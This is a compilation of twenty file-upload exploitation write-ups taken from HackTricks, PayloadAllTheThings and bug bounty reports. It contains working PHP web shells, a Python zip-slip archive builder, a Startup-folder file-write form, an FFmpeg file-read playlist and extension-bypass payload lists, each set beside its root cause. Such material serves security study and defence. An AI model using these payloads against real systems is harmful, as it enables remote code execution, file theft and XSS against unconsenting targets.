# File Upload — Techniques

20 step-by-step write-ups.

## The Database Said No. The Disk Said Yes.

**Target:** Laravel 11 + Vue.js platform on Nginx 1.24.0 / PHP-FPM 8.3.36 (target.com, redacted)

1. Read the frontend bundle `app-d8f9a2b1.js` and extracted the undocumented upload contract: `POST /api/v1/files` with `baseURL: https://target.com/api/v1` and fields `type`, `media_type`, `file`.
2. Sent the upload with only the file (422, `type`/`media_type` required), then with all three fields and `media_type=image` — a 500 caused by `Intervention\Image` GD failing to decode the PHP file (dead end).
3. Resent with `media_type=file` and a `.php` shell; got a 500 `SQLSTATE[23000]: Column 'ext' cannot be null` whose SQL log leaked the generated storage path `uploads/file/1710000000abcd-shell.php`.
4. Requested `https://target.com/storage/uploads/file/1710000000abcd-shell.php` with a plain GET and got 200 with `RCE_POC::Linux ... PHP8.3.36` output running as `uid=33(www-data)`.
5. Confirmed from source (`App\Traits\FileUploadTrait`, `FileController.php`) that the file is written with `$file->storeAs('uploads/file', $generatedRandomName)` before `File::create([...])`, with no cleanup on exception.
6. For a clean 200 path, prepended binary bytes to the `<?php` payload so `finfo` returned `application/octet-stream` (ext `bin`, insert succeeds) while `getClientOriginalName()` still named the stored file `.php`; the 200 JSON handed back the full public URL.
7. Also confirmed `destroy` only calls `$model->delete()`, leaving the uploaded executable on disk after "deletion" in the UI.
Root cause: Non-atomic upload writes the file into a PHP-executable public directory before the metadata insert, and the stored filename is built from the client-supplied original name.

> Source: https://medium.com/@0xSpiderx/the-database-said-no-the-disk-said-yes-fef694d74e89

---

## Auto-handled HTML file inputs in crawlers / browser automation → local arbitrary file write

**Target:** N/A (reference: HACKTRICKS)

Some **browser-powered crawlers** and automation frameworks try to interact with discovered `<input type="file">` elements by **creating a local temporary file** and automatically selecting it in the browser. If the local filename is derived from **page-controlled metadata** such as `accept`, `name`, or `value`, the target website can turn ordinary crawling into a **local arbitrary file write**.

Typical vulnerable flow:

1. The crawler discovers a file input and decides to auto-populate it.
2. It derives a **local filename** from attacker-controlled HTML attributes.
3. It writes attacker-controlled bytes to that path.
4. It calls a browser API such as `selectFile()` on the generated path.

If the implementation accepts any `accept` token starting with `.` as a harmless extension, a payload like `./../../../../target/path/payload.bat` may bypass the check while still carrying **path traversal**. When this string is later passed to `Path.resolve()` / `Path.Combine()` without canonicalization and a **"must stay under temp dir"** check, the final write can escape the temporary directory.

Minimal malicious form:

```html
<form action="/upload" method="post" enctype="multipart/form-data">
  <input type="file" name="upload"
         value="calc.exe"
         accept="./../../../../Roaming/Microsoft/Windows/Start Menu/Programs/Startup/burp_calc.bat">
</form>
```

In that pattern:

- `value` becomes the **local file content** (`calc.exe` in the example).
- `accept` becomes part of the **local filename/path**.
- The result is an **attacker-controlled text file write** anywhere writable if the parent directory already exists.

A practical Windows chain is to target the current user's **Startup** folder so the dropped `.bat` executes on the next logon:

```text
C:\Users\<username>\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\burp_calc.bat
```

This is not limited to Burp. Apply the same review to **headless browsers**, **web security scanners**, **test automation**, **RPA bots**, and any tool that processes hostile pages while trying to be "helpful" with file uploads.

Quick audit checklist:

- Never reuse HTML attributes as filesystem paths.
- Reject `/`, `\\`, `..`, drive letters, UNC prefixes, and absolute paths.
- Generate the temp filename server-side/tool-side.
- Canonicalize the final path and verify it still starts with the intended base directory before writing.
- Treat any auto-filled file input as a potential **local file write sink**, not just a browser interaction.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Bypass file extensions checks

**Target:** N/A (reference: HACKTRICKS)

1. If they apply, the **check** the **previous extensions.** Also test them using some **uppercase letters**: _pHp, .pHP5, .PhAr ..._
2. _Check **adding a valid extension before** the execution extension (use previous extensions also):_
   - _file.png.php_
   - _file.png.Php5_
3. Try adding **special characters at the end.** You can use Burp to **brute-force** ASCII and Unicode characters. (_You can also combine this with the previously mentioned extensions._)
   - _file.php%20_
   - _file.php%0a_
   - _file.php%00_
   - _file.php%0d%0a_
   - _file.php/_
   - _file.php.\\_
   - _file._
   - _file.php...._
   - _file.pHp5...._
4. Try to bypass the protections **tricking the extension parser** of the server-side with techniques like **doubling** the **extension** or **adding junk** data (**null** bytes) between extensions. _You can also use the **previous extensions** to prepare a better payload._
   - _file.png.php_
   - _file.png.pHp5_
   - _file.php#.png_
   - _file.php%00.png_
   - _file.php\x00.png_
   - _file.php%0a.png_
   - _file.php%0d%0a.png_
   - _file.phpJunk123png_
5. Add **another layer of extensions** to the previous check:
   - _file.png.jpg.php_
   - _file.php%00.png%00.jpg_
6. Try to put the **exec extension before the valid extension** and pray so the server is misconfigured. (useful to exploit Apache misconfigurations where anything with extension** _**.php**_**, but** not necessarily ending in .php** will execute code):
   - _ex: file.php.png_
7. Using **NTFS alternate data stream (ADS)** in **Windows**. In this case, a colon character ":” will be inserted after a forbidden extension and before a permitted one. As a result, an **empty file with the forbidden extension** will be created on the server (e.g. "file.asax:.jpg”). This file might be edited later using other techniques such as using its short filename. The "**::$data**” pattern can also be used to create non-empty files. Therefore, adding a dot character after this pattern might also be useful to bypass further restrictions (.e.g. "file.asp::$data.”)
8. Try to break the filename limits. The valid extension gets cut off. And the malicious PHP gets left. AAA<--SNIP-->AAA.php

```
   # Linux maximum 255 bytes
   /usr/share/metasploit-framework/tools/exploit/pattern_create.rb -l 255
   Aa0Aa1Aa2Aa3Aa4Aa5Aa6Aa7Aa8Aa9Ab0Ab1Ab2Ab3Ab4Ab5Ab6Ab7Ab8Ab9Ac0Ac1Ac2Ac3Ac4Ac5Ac6Ac7Ac8Ac9Ad0Ad1Ad2Ad3Ad4Ad5Ad6Ad7Ad8Ad9Ae0Ae1Ae2Ae3Ae4Af5Af6Af7Af8Af9Ag0Ag1Ag2Ag3Ag4Ag5Ag6Ag7Ag8Ag9Ah0Ah1Ah2Ah3Ah4Ah5Ah6Ah7Ah8Ah9Ai0Ai1Ai2Ai3Ai4 # minus 4 here and adding .png
   # Upload the file and use the response to determine how many characters it allows; assume 236
   python -c 'print "A" * 232'
   AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
   # Make the payload
   AAA<--SNIP 232 A-->AAA.php.png
   ```
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Other Tricks to check

**Target:** N/A (reference: HACKTRICKS)

- Find a vulnerability to **rename** the file already uploaded (to change the extension).
- Find a **Local File Inclusion** vulnerability to execute the backdoor.
- **Possible Information disclosure**:
  1. Upload **several times** (and at the **same time**) the **same file** with the **same name**
  2. Upload a file with the **name** of a **file** or **folder** that **already exists**
  3. Uploading a file with **"." , "..", or "…" as its name**. For instance, in Apache in **Windows**, if the application saves the uploaded files in "/www/uploads/" directory, the "." filename will create a file called 
  uploads” in the "/www/" directory.
  4. Upload a file that may not be deleted easily such as **"…:.jpg"** in **NTFS**. (Windows)
  5. Upload a file in **Windows** with **invalid characters** such as `|<>*?”` in its name. (Windows)
  6. Upload a file in **Windows** using **reserved** (**forbidden**) **names** such as CON, PRN, AUX, NUL, COM1, COM2, COM3, COM4, COM5, COM6, COM7, COM8, COM9, LPT1, LPT2, LPT3, LPT4, LPT5, LPT6, LPT7, LPT8, and LPT9.
- Try also to **upload an executable** (.exe) or an **.html** (less suspicious) that **will execute code** when accidentally opened by victim.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Decompress in different folders

**Target:** N/A (reference: HACKTRICKS)

The unexpected creation of files in directories during decompression is a significant issue. Despite initial assumptions that this setup might guard against OS-level command execution through malicious file uploads, the hierarchical compression support and directory traversal capabilities of the ZIP archive format can be exploited. This allows attackers to bypass restrictions and escape secure upload directories by manipulating the decompression functionality of the targeted application.

An automated exploit to craft such files is available at [**evilarc on GitHub**](https://github.com/ptoomey3/evilarc). The utility can be used as shown:

```python
# Listing available options
python2 evilarc.py -h
# Creating a malicious archive
python2 evilarc.py -o unix -d 5 -p /var/www/html/ rev.php
```

Additionally, the **symlink trick with evilarc** is an option. If the objective is to target a file like `/flag.txt`, a symlink to that file should be created in your system. This ensures that evilarc does not encounter errors during its operation.

Below is an example of Python code used to create a malicious zip file:

```python
#!/usr/bin/python
import zipfile
from io import BytesIO

def create_zip():
    f = BytesIO()
    z = zipfile.ZipFile(f, 'w', zipfile.ZIP_DEFLATED)
    z.writestr('../../../../../var/www/html/webserver/shell.php', '<?php echo system($_REQUEST["cmd"]); ?>')
    z.writestr('otherfile.xml', 'Content of the file')
    z.close()
    zip = open('poc.zip','wb')
    zip.write(f.getvalue())
    zip.close()

create_zip()
```

**Abusing compression for file spraying**

For further details **check the original post in**: [https://blog.silentsignal.eu/2014/01/31/file-upload-unzip/](https://blog.silentsignal.eu/2014/01/31/file-upload-unzip/)

1.  **Creating a PHP Shell**: PHP code is written to execute commands passed through the `$_REQUEST` variable.

```php
    <?php
    if(isset($_REQUEST['cmd'])){
        $cmd = ($_REQUEST['cmd']);
        system($cmd);
    }?>
    ```

2.  **File Spraying and Compressed File Creation**: Multiple files are created and a zip archive is assembled containing these files.

```bash
    root@s2crew:/tmp# for i in `seq 1 10`;do FILE=$FILE"xxA"; cp simple-backdoor.php $FILE"cmd.php";done
    root@s2crew:/tmp# zip cmd.zip xx*.php
    ```

3.  **Modification with a Hex Editor or vi**: The names of the files inside the zip are altered using vi or a hex editor, changing "xxA" to "../" to traverse directories.

```bash
    :set modifiable
    :%s/xxA/../g
    :x!
    ```
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## CVE - FFMpeg HLS

**Target:** N/A (reference: PATT)

FFmpeg is an open source software used for processing audio and video formats. You can use a malicious HLS playlist inside an AVI video to read arbitrary files.

1. `./gen_xbin_avi.py file://<filename> file_read.avi`
2. Upload `file_read.avi` to some website that processes videofiles
3. On server side, done by the videoservice: `ffmpeg -i file_read.avi output.mp4`
4. Click "Play" in the videoservice.
5. If you are lucky, you'll the content of `<filename>` from the server.

The script creates an AVI that contains an HLS playlist inside GAB2. The playlist generated by this script looks like this:

```ps1
#EXTM3U
#EXT-X-MEDIA-SEQUENCE:0
#EXTINF:1.0
GOD.txt
#EXTINF:1.0
/etc/passwd
#EXT-X-ENDLIST
```

More payloads in the folder `CVE FFmpeg HLS/`.
Root cause: N/A (reference technique, no target context)

> Source: PayloadAllTheThings

---

## File Upload Vulnerabilities

**Target:** N/A (reference: personal security KB)

1. Find file upload functionality (avatar, profile pic, import, attachment)
2. Upload a benign image first — confirm upload path from response or page source
3. Probe extension — try .php, .php5, .phtml, .shtml, .phar
4. Probe content-type — try changing to image/jpeg while keeping .php extension
5. If blocked: try null byte (%00), double extension (shell.php.jpg), case variation (shell.PHP)
6. If magic bytes checked: prepend GIF89a; or JFIF before PHP code
7. Upload path traversal: filename=../../shell.php
8. If only images served from CDN/static host: look for .htaccess upload to override MIME type

Root cause: N/A (reference technique, no target context)

---

## Unrestricted File Upload to RCE on an Alternate-Port Host (HackerOne Private Program)

**Target:** HackerOne private program (subdomain on port 8443, redacted)

**Severity/Bounty:** - (bounty paid)

1. Enumerate subdomains: subfinder -d domain.com > subs.txt.
2. Search Shodan with hostname:"domain.com" 200 to surface hosts missing from the subdomain list.
3. One host on port 8443 accepted uploads of any file type.
4. Upload a PHP webshell (<?php system($_GET['cmd']); ?>) and note the uploads directory from the response.
5. Request https://host:8443/uploads/test.php?cmd=id and confirm command execution.
Root cause: The upload endpoint on the port-8443 host performed no type/extension validation and served uploaded files from a web-executable directory.

> Source: https://starlox.medium.com/file-upload-rce-to-bounty-hackerone-928e8e5b375e

---

## PHP Upload to LFI via a Leaked JWT Secret When Shell Functions Are Disabled

**Target:** black-box pentest (new web app)

1. Map the app and find the document/image upload; it does not block PHP files.
2. Upload `<?php system($_GET['chux']) ?>` — the file is stored, but the client says `system`/`exec`/`passthru` are disabled in php.ini.
3. Enumerate the actual disable_functions and enabled extensions (Acunetix PHP probe or a `phpinfo()` upload) to find a usable primitive.
4. Look for a leaked JWT secret in the app/config and forge an admin token to reach the file manager.
5. Use the upload + a path-traversal/LFI primitive to include the uploaded file (or read config), reaching the application database.
Root cause: The upload accepted executable PHP while the server-side function blacklist only blocked a few shell functions, and a leaked JWT secret allowed token forgery — together enabling LFI and database access.

> Source: https://medium.com/@red.whisperer/from-file-upload-to-lfi-a-journey-to-exploitation-02ab5e1a7d0a

---

## SVG profile-image upload to stored XSS on TikTok ($2,500)

**Target:** TikTok

**Severity/Bounty:** $2,500

1. Upload an `.svg` file as a profile image / avatar.
2. The server accepts the SVG and serves it inline with `Content-Type: image/svg+xml` from the application origin.
3. Put `<script>` or an `onload` handler inside the SVG; when the avatar URL is opened or embedded, the script runs in the TikTok origin.
4. Use it to act as the victim (CSRF-style actions, token access). Paid $2,500.
Root cause: SVG is treated as a safe image format: it is stored and served inline without Content-Disposition: attachment, sandboxing or script stripping.

> Source: https://infosecwriteups.com/this-simple-trick-will-exploit-image-uploads-2500-tiktok-bug-bounty-41fc01128ee

---

## PHP upload to RCE by rewriting .htaccess through a path-traversal filename

**Target:** Bug bounty program (edu.target.com)

**Severity/Bounty:** High severity

1. Find the image upload on the education subdomain; a random extension (`.omar`) is rejected, so validation is a blacklist.
2. Bypass it with case: `rce.pHp` uploads successfully.
3. Requesting the uploaded PHP does not execute - the upload directory has `.htaccess` with `php_flag engine off`.
4. Scenario A: upload your own `.htaccess` containing `php_flag engine on` into a deeper subdirectory so it overrides the parent directory's config.
5. Scenario B: filenames are rewritten, so use path traversal in the filename/parameter to place `.htaccess` in the target directory.
6. Request the uploaded PHP again - with the engine re-enabled it executes, giving RCE.
Root cause: Upload validation is a case-sensitive blacklist, and the upload directory's execution lock lives in a writable `.htaccess` that a second upload (plus traversal) can override.

> Source: https://infosecwriteups.com/how-i-abused-the-file-upload-function-to-get-a-high-severity-vulnerability-in-bug-bounty-7cdcf349080b

---

## Disabling JavaScript revealed a hidden upload form that took a reverse shell

**Target:** Private bug bounty target - file upload feature hidden behind JS

**Severity/Bounty:** Not stated

1. Disable JavaScript before browsing: Burp Proxy -> Options -> Match and Replace, or a browser profile/extension toggle. The site's functionality is built by JS, so turning it off exposes whatever is server-rendered but hidden.
2. Browse the site with JS off. Some pages break - use a second, JS-enabled browser to copy the correct paths from the address bar and keep hopping back and forth.
3. On one of those pages an upload form appears that is not reachable with JS on - the feature was hidden (probably mid-development) but still deployed.
4. Note the form's CSRF token: the JS normally fetches it, so grab it from the JS-enabled session and add it manually to the request in Repeater (it did not rotate per session here).
5. Submit the form with a reverse-shell payload (`.php`/`.aspx`/`.jsp` depending on the stack) - no extension or content-type validation.
6. Trigger the shell and catch the callback.
7. Report unrestricted upload plus the exposure of an unfinished feature: hidden is not protected, and the endpoint must be removed or authorized server-side.
Root cause: An unfinished upload endpoint remained deployed and was only hidden by client-side JavaScript; the server accepted any file type, so an authenticated user could upload a web shell.

> Source: https://infosecwriteups.com/disabling-js-for-the-win-9d13c606f910

---

## The profile-picture upload kept the original filename, so a PHP one-liner was served and executed from the storage path

**Target:** e-learning platform of a Dutch government programme (NCSC-NL)

**Severity/Bounty:** Critical RCE (swag awarded)

1. On the Laravel e-learning portal, register and test the profile picture upload: a `.txt` file is accepted, the display copy is renamed to `.jpg`, and the URL shows `/storage/<userid>/...`.
2. Read the URL structure carefully: the original file stays in `/storage/<userid>/` under its own name while a converted copy is written to a `conversions` sub-directory - only the converted copy was checked.
3. Request the original path (`/storage/<userid>/my-image.txt`): the raw file is served as-is, so the upload directory is directly web-accessible and executable.
4. Upload a PHP one-liner named `<?php system($_GET['cmd']);?>`; the conversion step does not stop it.
5. Open the uploaded file with `?cmd=id` - the command output renders in the page: RCE as the web user.
6. Report to the national CERT and remove the shell on request - they explicitly asked that no shell be left on their system.
7. Takeaway: after every upload, fetch the original path and not only the rendered one, and work out which extension decides the handler.
Root cause: The upload endpoint validated and served the converted copy but left the original file in a web-accessible directory under its uploaded name and extension, so an executable file was served and executed.

> Source: https://medium.com/@nayeems3c/unveiling-rce-on-dutch-government-website-f001a1c5b4fb

---

## A Filestack key in the JS let me read and delete the site's own stored files through the storage alias

**Target:** E-commerce platform (bug bounty)

**Severity/Bounty:** High (read and delete of stored files)

1. Sweep the JS bundles for endpoints and keys (BurpJsLinkFinder / JSminer) - among client-side PayPal and Datadog keys, one Filestack key stands out, and the app exposes a `/filestack-upload` endpoint.
2. Validate the key against Filestack's API: `POST https://www.filestackapi.com/api/store/S3?key=MY_API_KEY` (add `policy` and `signature` when the app requires them) returns a response confirming the key belongs to the application.
3. The upload response shows where the app stores files - its own S3 bucket - so the Filestack storage alias to use is `S3` with that bucket path.
4. Replay the application's own upload URL/alias with the exposed key to read and delete files the site stored for other users.
5. Prove impact with your own file first, then read a file belonging to another account; restore anything you delete.
6. Report the exposed key with its permissions (store/read/delete) and the storage alias it grants.
Root cause: A third-party file-upload service key with store/read/delete rights was shipped in the public JavaScript and never rotated or restricted, so anyone could act on the application's files through the provider's API.

> Source: https://systemweakness.com/how-i-was-able-to-modify-and-delete-any-users-data-file-filestack-api-7377bc52856f

---

## WordPress cubewp-framework arbitrary file upload - recursive cleanup bug ($this-less method call) leaves malicious files on disk (CVE-2024-30500)

**Target:** WordPress plugin cubewp-framework <= 1.1.12 (Patchstack)

**Severity/Bounty:** CVE-2024-30500

1. Audit the import feature: uploaded zip archives are extracted and then cleaned up by CubeWp_Import::rmdir_recursive().
2. Read the cleanup code: inside the class method, the recursive call is written as rmdir_recursive("$dir/$file") WITHOUT the $this-> prefix - PHP resolves it in global scope, finds nothing, and throws 'Uncaught Error: Call to undefined function rmdir_recursive()'.
3. The error halts execution before unlink() runs, so uploaded files are never removed.
4. Craft the malicious zip with the payload inside a SUB-DIRECTORY: the undefined-function error triggers while walking the sub-directory, guaranteeing the malicious files survive the (broken) cleanup.
5. Upload through the import endpoint - the malicious file persists on disk (arbitrary file upload / webshell drop).

Root cause: Zip upload is permitted without adequate validation, and the cleanup routine's missing $this-> prefix makes it fatally error out before deleting files, converting a temporary upload into a persistent arbitrary file write.

> Source: https://medium.com/@zpbrent/how-i-find-an-arbitrary-file-upload-vulnerability-with-a-unique-bypass-8d679f45a497

---

## XHTML extension bypass - image upload accepts .xhtml when svg/html/xml are blocked, yielding XSS

**Target:** target's feedback section (image upload)

**Severity/Bounty:** ->

1. Locate the feedback image upload and capture the multipart request.
2. Change the filename extension filename="...jpg" to .svg - upload succeeds but the stored SVG path is not accessible (no execution).
3. Change the storage path parameter name="help/feedback/.../file.jpg" to .svg - server errors.
4. Try svg, html and xml extensions in both positions - all error.
5. Try .xhtml - accepted: modify the file content to an XHTML XSS payload, upload, and access the stored file - the script executes.
6. When upload filters block the obvious scriptable extensions, enumerate the full family of XML/HTML content types (.xhtml is frequently forgotten).

Root cause: The upload filter's extension blacklist omits .xhtml, and the stored file is served in a browser-executable XHTML context.

> Source: https://medium.com/@xiaodongsec/an-interesting-case-of-xss-caused-by-file-upload-86bdfb09408f

---

## Sibling action endpoints - uploadImg.action blocks SVG, but uploadImage.action and uploadFile.action accept it

**Target:** customer-service / feedback upload system (undisclosed)

**Severity/Bounty:** -> (stored XSS)

1. Locate the upload endpoint: /uploadfile/file/uploadImg.action (shared by the customer service and feedback features).
2. Try direct uploads of .svg, .html, .xml - all rejected with errors.
3. FUZZ the action name in the path: uploadImg.action -> uploadImage.action and -> uploadFile.action.
4. Both sibling endpoints accept SVG and XML files - upload an SVG carrying the XSS payload.
5. Access the returned upload path - the stored file renders and the payload executes (stored XSS).
6. Technique: when an upload endpoint blocks extensions, enumerate its sibling action/route names (Img/Image/File, upload/uploadFile/uploadFileByUser...) - restrictions are configured per-route and siblings are often forgotten.

Root cause: The extension filter is bound to the specific uploadImg.action route, while sibling upload actions on the same service accept scriptable file types without the filter.

> Source: https://medium.com/@xiaodongsec/modify-the-request-path-to-bypass-upload-restrictions-leading-to-an-xss-vulnerability-0610a893ff1a

---

## Multipart Content-Type swap plus local-to-com rewrite - text/html body sneaks past the upload filter

**Target:** file upload feature (undisclosed)

**Severity/Bounty:** -> (XSS)

1. Try modifying the file extension and fuzzing the upload interface - the filter holds (this target's extension checks are solid).
2. Look at the MULTIPART Content-Type of the file part instead: change Content-Type: image/jpeg to Content-Type: text/html while keeping the rest of the request.
3. The upload is accepted; the response returns a file path on a domain ending in 'local.' (an internal hostname leaked in the response).
4. Rewrite the 'local' label to 'com' in the returned URL - the file is publicly reachable at the corrected domain.
5. Access it: the text/html content renders and the XSS payload executes.
6. Technique: (1) the multipart part's Content-Type is a separate bypass axis from the extension - always try text/html, image/svg+xml and application/xhtml+xml there; (2) when the API leaks an internal (.local/.internal) hostname for the stored file, try the public TLD rewrite before assuming it is unreachable.

Root cause: The upload filter validates the file extension but not the multipart Content-Type, and the stored file is served from a public sibling of the internal hostname returned by the API.

> Source: https://medium.com/@xiaodongsec/xss-vulnerability-caused-by-modifying-the-content-type-5118e2d02286

---

## Double-extension filename - 120.png becomes 120.html.png and the stored file executes

**Target:** file upload feature (undisclosed)

**Severity/Bounty:** -> (XSS)

1. Capture the upload request; the multipart part carries filename="120.png".
2. Change the filename to "120.html.png" (insert .html before the final extension) and re-send.
3. The upload succeeds and the stored file is served/executed such that the HTML content renders - the XSS payload fires on access.
4. Technique: the classic double-extension bypass still lands on filters that only inspect the LAST extension; also try .svg.png, .xhtml.png and trailing dot/space variants in the same family.

Root cause: The upload filter validates only the final extension of the multipart filename while the storage/serving layer interprets the earlier .html segment, letting HTML content execute.

> Source: https://medium.com/@xiaodongsec/a-simple-file-upload-bypass-causing-xss-attack-6cbbb4c42070

---

## Paste-vs-upload asymmetry - Ctrl+V'ing a file into a contentEditable field bypasses the attachment pipeline's sanitization

**Target:** Microsoft Outlook Web; security research accepted and being addressed by Microsoft

**Severity/Bounty:** JS execution and attacker-controlled page render under attachment.outlook.live.net (a Microsoft subdomain, cookie-separated from outlook.live.com); delivered to any recipient via a normal email

1. Compare the two ingestion lanes for the SAME file: attach (upload) vs copy/paste. Uploading test.svg as an attachment made it available for download (with some file types blocked by the server's rules), but Ctrl+C/Ctrl+V of the same file into the contentEditable email body rendered its content INLINE - no security filtering applied.
2. Understand the mechanism: contentEditable/designMode editors query the Clipboard API on paste; a text-based file (SVG is XML) is treated as HTML text rather than as a file, so its raw markup is inserted into the body - the attachment pipeline's validators never run on it.
3. Payload 1 (in-domain phishing): an SVG whose foreignObject wraps an XHTML body with a full-viewport iframe to the attacker's page - the fake page renders under attachment.outlook.live.net and looks like an official Microsoft page. Limits observed: the iframe would not load raw IP or plain-HTTP sources, so a real domain with HTTPS was needed.
4. Payload 2 (XSS): an SVG with an inline <script>alert(origin)</script> - JavaScript executes on attachment.outlook.live.net. The subdomain is cookie-separated from outlook.live.com, so scope the impact to JS execution on a trusted subdomain rather than session theft.
5. Delivery: send the email to the victim, right-click the rendered image in the body and copy the auto-generated Outlook URL - a victim-ready link that renders the payload.
6. Technique: (1) for EVERY upload/attachment feature, test the PASTE lane (and drag-drop) with the same file - rich-text editors often insert pasted text-based files (SVG, HTML, XML) as raw markup, entirely bypassing the upload validation; (2) the root pattern is sanitize-on-upload / trust-on-paste - enumerate every ingestion path (attach, paste, drag-drop, direct API upload, forward/reply) and diff which paths validate; (3) SVG foreignObject->iframe is the in-domain phishing primitive; (4) the tell that a second lane exists: the same file behaves DIFFERENTLY depending on how it enters the editor - any such asymmetry is a validation gap.

Root cause: Security filtering was applied only on the attachment/upload path; the paste path (contentEditable editor consuming the Clipboard API) inserted text-based file content as raw HTML in the email body without passing it through the same sanitization.

> Source: https://infosecwriteups.com/new-technique-bypass-file-upload-4c18cef9f9ed
